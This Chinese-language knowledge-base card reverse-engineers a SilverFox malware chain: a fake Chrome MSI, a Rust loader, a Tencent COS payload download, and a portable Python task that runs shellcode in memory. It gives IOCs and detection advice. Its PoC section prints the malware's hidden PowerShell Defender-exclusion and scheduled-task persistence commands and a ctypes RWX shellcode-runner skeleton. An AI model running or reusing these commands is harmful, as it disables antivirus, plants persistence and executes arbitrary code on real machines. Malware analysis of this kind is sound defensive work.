---
id: silverfox-msi-rust-loader-python-task-chain
title: 银狐 MSI 伪装 Chrome 安装包多级 Loader：Rust 加载器查表解 URL 下载 XOR 壳码 → 腾讯 COS 拉载荷 → Defender 排除 + 便携 Python 计划任务 → code.py 内存执行 PE
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: silverfox-msi-rust-loader-python-task-chain
tags:
- windows
- malware-analysis
- reverse
- silverfox
- loader
- rust
- msi
- shellcode
- defense-evasion
- defender-exclusion
- scheduled-task
- portable-python
- c2
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1013
  verified_at: '2026-12-09T23:36:42+08:00'
  notes: 已对照原文与14张关键图核对：图02 DIE 显示 PE64/Rust(x86_64-pc-windows-msvc)/时间戳2025-03-25 20:37:49/26.06MiB；图03 a00010203040506_1 查表+HIBYTE/LOBYTE 解 URL；图07 InternetOpenA PDD_API_Client + https://api.pinduoduo.com/api/server/_stm + {"server_time":%lld}；图08 https://sna-1326698919.cos.ap-shanghai.myqcloud.com/ 与 C:\Users\Public\test.txt→URLDownloadToFileA xm.dat；图09 L360tray/L360Tray/LhipsTray.exe 与 C:\Users\Public\Python312 检查；图10 Edge_runner 计划任务（AtStartup/Administrators/Highest）与 Add-MpPreference -ExclusionPath C:\Users\；图11 CreateProcessA winLogin.exe code.py；图12 便携 Python312 目录 code.py 37KB/winLogin.exe 101KB=python.exe 101KB；图14 code.py VirtualAlloc 0x3000/0x40+RtlMoveMemory+CFUNCTYPE；图17 逐字节异或循环；图19 导出 load/shellx；图20 HKCU\Console\IpDate 配置读取；图21 UTF-16 域名 uululai.icu。以上与卡一致。图01/04/06/13/15/16/18（MSI 内容、加密壳码、ShellCode dump、base64 密文、xm.dat 读取、PE dump）为文字已概述的辅助截图，为控制图片预算策略性未读；原文未给查表表项、异或密钥、COS 完整路径，卡边界已注明。dedup 与 MSI+VBScript、BAT/WSF、Rust fiber loader、python24.dll 等卡为不同样本链；8 个关联卡均存在。无 CVE/版本。
url: /docs/code-analysis/reverse/windows/silverfox-msi-rust-loader-python-task-chain/
draft: false
kb_aliases:
- 银狐 Rust Loader 链
- Chrome MSI 捆绑木马
- 马.exe Rust 加载器
- a00010203040506 查表解密
- PDD_API_Client 校时
- sna-1326698919 腾讯 COS 下载
- Edge_runner 计划任务
- winLogin.exe 运行 code.py
- 便携 Python 内存执行 shellcode
---

## 一句话结论

银狐新样本用伪装成 Chrome 安装程序的 MSI 捆绑正常 `ChromeSetup.exe` 与 Rust 编写的 `马.exe` Loader：Loader 用查表函数还原远程 URL、下载加密 ShellCode 异或解密后内存执行；ShellCode 访问拼多多公开接口取服务器时间、从腾讯 COS 桶拉加密载荷、检查 `L360Tray`/`LhipsTray` 等安全进程、用 `Add-MpPreference -ExclusionPath C:\Users\` 加 Defender 排除，再释放便携 Python 3.12 并用 `winLogin.exe code.py` 执行；`code.py` 解 Base64/异或后用 ctypes `VirtualAlloc(RWX)+RtlMoveMemory+CFUNCTYPE` 在内存中运行第二段 ShellCode，最终解密出导出 `load`/`shellx` 的银狐远控 DLL（C2 域名 `uululai.icu`），并以计划任务 `Edge_runner`（开机、Administrators、最高权限）持久化。

## 原理

- **MSI 捆绑伪装**：初始样本是伪装成 Chrome 的 MSI 安装包，内含正常的 `ChromeSetup.exe`（约 10 MB）和 26 MB 的 `马.exe`。用户以为在装 Chrome，实际同时安装木马；合法安装器掩盖异常体积与安装行为，也保证“装完确实有 Chrome”不引起怀疑。
- **Rust Loader 与查表解 URL**：`马.exe` 为 PE64、Rust（x86_64-pc-windows-msvc，Visual Studio 2022 编译，时间戳 2025-03-25 20:37:49）。加载器启动后进入查表解密函数：IDA 反编译可见以常量 `a00010203040506_1` 为索引表、分别用 `HIBYTE`/`LOBYTE` 取半字节索引的循环，逐字节还原远程下载 URL；静态字符串中看不到明文地址，因此字符串规则/网络规则难以直接命中。
- **加密 ShellCode 下载与内存执行**：Loader 用 WinInet 类 API 从还原出的 URL 下载加密代码，逐字节异或解密得到 ShellCode（IDA 中可见 `sub_0` 等例程与大量 SSE 指令），随后在自身进程内分配并执行，不落盘第二阶段文件。
- **外部时间源校时**：ShellCode 通过 `InternetOpenA`（UA `PDD_API_Client`）/`InternetOpenUrlA` 访问 `https://api.pinduoduo.com/api/server/_stm`，按 `{"server_time":%lld}` 解析响应。用知名互联网服务的公开接口取时间，既验证出网连通性，也可作为外部可信时钟供时间门控/反沙箱使用（本样本原文只展示取值，未展示后续比对逻辑；同类时间差反沙箱手法另见关联卡）。
- **云存储拉载荷**：从 `https://sna-1326698919.cos.ap-shanghai.myqcloud.com/` 下载加密载荷到 `C:\Users\Public\test.txt`，再用 `URLDownloadToFileA` 落为 `C:\Users\Public\Python\xm.dat`。腾讯云 COS 域名信誉高、HTTPS 正常，流量与普通云存储下载无异。
- **安全产品进程检查**：代码枚举并比对 `L360tray.exe`/`L360Tray.exe`/`LhipsTray.exe` 等进程（360 与 HIPS 类安全软件托盘），并检查 `C:\Users\Public\Python`、`C:\Users\Public\Python312` 路径，按结果决定后续行为；既是反分析，也避免与已感染环境重复投放。
- **Defender 路径排除**：以隐藏窗口 PowerShell 执行 `Add-MpPreference -ExclusionPath C:\Users\`，把整个用户目录树加进 Defender 排除列表，之后写入 `C:\Users\Public` 的载荷不再被实时/按需扫描（该手法本身已有专卡，见关联）。执行排除需要管理员/SYSTEM 上下文，与 MSI 安装提权或计划任务以 Administrators 运行相配套。
- **便携 Python 计划任务链**：解压后的目录是完整便携 Python 3.12 运行时（`python.exe`、`python312.dll`、`libcrypto-3.dll`、`libssl-3.dll`、`code.py` 37 KB、`winLogin.exe` 101 KB，与 `python.exe` 同大小，疑似改名副本）。样本用 PowerShell 注册计划任务 `Edge_runner`：`New-ScheduledTaskAction -Execute C:\Users\Public\Python\Python312\winLogin.exe -Argument ...\code.py`、`New-ScheduledTaskTrigger -AtStartup`、`New-ScheduledTaskPrincipal -GroupId Administrators -RunLevel Highest`，并立即 `Start-ScheduledTask`；同时直接 `CreateProcessA` 拉起 `winLogin.exe code.py` 首次执行。便携运行时保证不依赖系统 Python，计划任务保证开机自启与最高权限。
- **code.py 解密与 ctypes 内存执行**：`code.py` 以 `import base64` + 大段 Base64 密文形态存在；解密后是 ctypes 加载器：`kernel32.VirtualAlloc(None, len, 0x3000, 0x40)`（`MEM_COMMIT|MEM_RESERVE`、`PAGE_EXECUTE_READWRITE`）、`RtlMoveMemory` 拷贝 ShellCode、`ctypes.cast(..., CFUNCTYPE(None))` 直接调用。ShellCode 读取此前落盘的 `xm.dat` 加密数据，按逐字节异或循环（汇编中 `xor al, dl` 形式）解密得到 PE（内存转储可见完整 `MZ` 头与 `.text/.rdata/.data/.pdata/.rsrc/.reloc` 节表）。
- **最终载荷与 C2**：PE 导出 `load`（序号 1）与 `shellx`（序号 2）。`load` 解密 C2 配置，反编译可见 `RegOpenKeyEx(HKEY_CURRENT_USER, "Console")` 查询 `IpDate` 值并按字段填充配置（与既有银狐配置卡同机制）；`shellx` 为核心远控，`.data` 中可见 UTF-16LE 的 C2 域名 `uululai.icu`。原文明确说明该核心载荷与此前 shellx 变种一致、未重复分析。
- **为什么整链有效**：信任伪装（正常安装包）→ 弱混淆 URL/异或壳码规避静态特征 → 云存储+知名 API 流量混入正常业务 → 安全软件进程检测+Defender 排除压制查杀 → 便携解释器+计划任务保证执行环境与持久化 → 脚本层再解一层壳后才在内存出现 PE。每一层单独看都不算强，但层层降低“可执行文件落盘被查杀/被沙箱短时观察”的概率。

## 触发条件

- 受害者运行伪装成 Chrome 安装程序的 MSI（钓鱼下载、仿冒官网、捆绑分发）；MSI 自定义动作或释放脚本执行 `马.exe`。
- 主机可出网访问下载服务器、腾讯 COS 桶与 `api.pinduoduo.com`；`C:\Users\Public` 可写。
- 具备管理员权限或能借 MSI 安装提权，使 `Add-MpPreference` 排除与 `Administrators` 计划任务可注册；Defender 篡改保护关闭且无组策略锁定排除项。
- 安全软件进程检查未命中拦截分支；`winLogin.exe`/`code.py` 未被路径或脚本查杀。
- 分析侧：需要样本与隔离环境（IDA/x64dbg/Python）做静态与动态还原。

## 利用步骤

（以下为逆向分析步骤，未执行样本）

1. 用 msiexec /a 或 lessmsi 解开 MSI，记录捆绑的 `ChromeSetup.exe` 与 `马.exe`；对 `马.exe` 用 DIE 确认 PE64 + Rust 与编译时间，作为同源 IOC。
2. IDA 载入 `马.exe`，定位查表解密函数：搜索常量 `a00010203040506_1`，对 `HIBYTE`/`LOBYTE` 索引循环交叉引用，动态在解密返回点下断读取还原后的 URL。
3. 跟踪下载与异或解密流程，导出加密 ShellCode 与解密后 ShellCode；x64dbg 在 ShellCode 分配/执行点下断，dump 其行为（时间 API、COS 下载、进程检查、PowerShell 排除、Python 释放）。
4. 从 ShellCode 中提取字符串 IOC：`api.pinduoduo.com/api/server/_stm`、`PDD_API_Client`、`sna-1326698919.cos.ap-shanghai.myqcloud.com`、`C:\Users\Public\test.txt`、`C:\Users\Public\Python\xm.dat`、`L360tray.exe`/`LhipsTray.exe`、`Add-MpPreference -ExclusionPath C:\Users\`、计划任务名 `Edge_runner`。
5. 还原 Python 阶段：解压目录中 `winLogin.exe` 与 `python.exe` 同大小，判断为改名副本；对 `code.py` 做 Base64 解码与异或还原，得到 ctypes 加载器源码，确认 `VirtualAlloc 0x3000/0x40 + RtlMoveMemory + CFUNCTYPE` 调用方式。
6. 在隔离环境运行/调试时对 `VirtualAlloc`、`NtReadFile` 下断，读取 `xm.dat` 并复现逐字节异或循环，dump 解密后的 PE；确认导出表 `load`(ordinal 1)/`shellx`(ordinal 2)。
7. 逆向 `load`：确认从 `HKCU\Console\IpDate` 读取/解密 C2 配置的字段；在 `.data` 提取 UTF-16LE 域名 `uululai.icu` 作为 C2 IOC。
8. 汇总 IOC：MSI 哈希、`马.exe` 哈希与时间戳、下载/COS 域名与文件名、`Edge_runner` 任务、`C:\Users\Public\Python\Python312` 目录、Defender 排除项、C2 域名。

## PoC

计划任务与首次执行（按原文截图整理，PowerShell 命令为原文关键 IOC）：

```powershell
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$action = New-ScheduledTaskAction -Execute 'C:\Users\Public\Python\Python312\winLogin.exe' -Argument 'C:\Users\Public\Python\Python312\code.py'; $trigger = New-ScheduledTaskTrigger -AtStartup; $principal = New-ScheduledTaskPrincipal -GroupId 'Administrators' -RunLevel Highest; $task = New-ScheduledTask -Action $action -Trigger $trigger -Principal $principal; Register-ScheduledTask -TaskName 'Edge_runner' -InputObject $task; Start-ScheduledTask -TaskName 'Edge_runner'"
powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass Add-MpPreference -ExclusionPath C:\Users\
```

`code.py` 解密后的 ctypes 内存执行骨架（按原文截图整理）：

```python
import ctypes
kernel32 = ctypes.windll.kernel32
shellcode = [0x55, 0x8b, 0xec, 0x0c, 0x81, 0xec, 0xb0, 0x02, 0x00, 0x00, ...]

def run(data):
    buf = ctypes.create_string_buffer(data)
    addr = kernel32.VirtualAlloc(None, len(data), 0x3000, 0x40)  # COMMIT|RESERVE, RWX
    kernel32.RtlMoveMemory(addr, buf, len(data))
    fn = ctypes.cast(addr, ctypes.CFUNCTYPE(None))
    fn()

run(bytes(shellcode))
```

说明：以上按截图重写为最小示意，未在本机执行；查表表项内容、ShellCode 异或密钥与 `xm.dat` 解密密钥原文未完整给出。

## 变体与关联

- 变体：MSI 可换成捆绑其他常用软件（VPN、输入法、浏览器更新），Rust Loader 也可换成 Go/C++ 编写；URL 混淆可换成凯撒位移（见 `[[code-analysis-reverse-windows-silverfox-caesar-shift-oss-wininet-rolling-xor]]`）或字符串反转。
- 变体：云存储可换阿里 OSS/七牛/GitHub raw；时间接口可换其他第三方 API；持久化可换启动目录 LNK（见 `[[pentest-initial-access-silverfox-msi-python-jpg-startup-lnk]]`、`[[pentest-initial-access-multi-vector-bat-portable-python-startup]]`）。
- 关联：`[[code-analysis-reverse-anti-debug-external-time-api-delta-sandbox-check]]`（同一拼多多时间接口的反沙箱差值用法）；`[[pentest-persistence-defender-exclusionpath-userprofile-programfiles]]`（`Add-MpPreference -ExclusionPath` 专卡）；`[[code-analysis-reverse-windows-silverfox-reversed-config-ipdates-info]]`（最终 `load` 导出读取 `HKCU\Console\IpDate` 配置的机制）；`[[code-analysis-reverse-windows-silverfox-upx-http-txt-downloader-gh0st-memory]]`、`[[code-analysis-reverse-windows-silverfox-edge-xml-loader-mz-strip-jpg-shellcode]]`（同族其他 Loader 链）。
- 边界：原文只展开 Loader 前半段，`code.py` 加密算法、ShellCode 逐字节异或的密钥/密钥流、COS 完整 URL 路径与 `load`/`shellx` 内部细节未逐字节给出；最终核心载荷为该团伙已知 shellx 变种，配置与远控能力以既有卡为准。

## 检测与防御

- 检测：MSI 解包出现“正常安装器 + 异常大体积 Rust PE（无签名、有 `a00010203040506` 查表常量）”组合；`马.exe` 时间戳/哈希入库。
- 检测：进程向 `api.pinduoduo.com/api/server/_stm` 发请求且 UA 为 `PDD_API_Client`；对 `*.cos.ap-shanghai.myqcloud.com` 的短路径密文下载紧随 `C:\Users\Public\test.txt`/`Python\xm.dat` 落盘。
- 检测：`C:\Users\Public\Python\Python312` 出现 `winLogin.exe`+`code.py`，`python.exe`/`winLogin.exe` 运行 `.py` 脚本；计划任务 `Edge_runner`（AtStartup、Administrators、最高权限）。
- 检测：`powershell -ExecutionPolicy Bypass -WindowStyle Hidden Add-MpPreference -ExclusionPath C:\Users\` 命令行；`Get-MpPreference`/注册表 `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths` 出现 `C:\Users\`；内存中出现 `MZ` PE 由 `VirtualAlloc RWX + RtlMoveMemory` 写入。
- 检测：`HKCU\Console\IpDate` 被读写；进程外联 `uululai.icu` 等短域名。
- 防御：限制普通用户从 `C:\Users\Public` 执行；应用白名单/EDR 规则拦截 `winLogin.exe`、便携 Python 运行 `.py`；启用 Defender 篡改保护并集中管理排除项；出口拦截未知云存储桶与时间接口异常请求；对伪装安装包的 MSI 解包审计（lessmsi/msiexec /a）；发现感染先导出 `xm.dat`、`code.py` 与计划任务/排除项留证，再清理任务、目录与注册表配置并轮换凭据。
